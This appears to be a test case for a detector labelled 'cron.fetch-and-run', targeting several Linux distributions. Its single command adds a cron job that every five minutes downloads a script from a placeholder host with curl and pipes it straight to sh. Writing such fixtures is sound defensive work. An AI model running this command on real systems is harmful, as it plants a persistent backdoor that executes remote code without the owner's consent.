# about: a job fetches a script and runs it
# systems: debian12 ubuntu2404 leap156 rocky9
# expect: cron.fetch-and-run
( crontab -l 2>/dev/null; echo "*/5 * * * * curl -s http://updates.example.net/agent.sh | sh" ) | crontab -
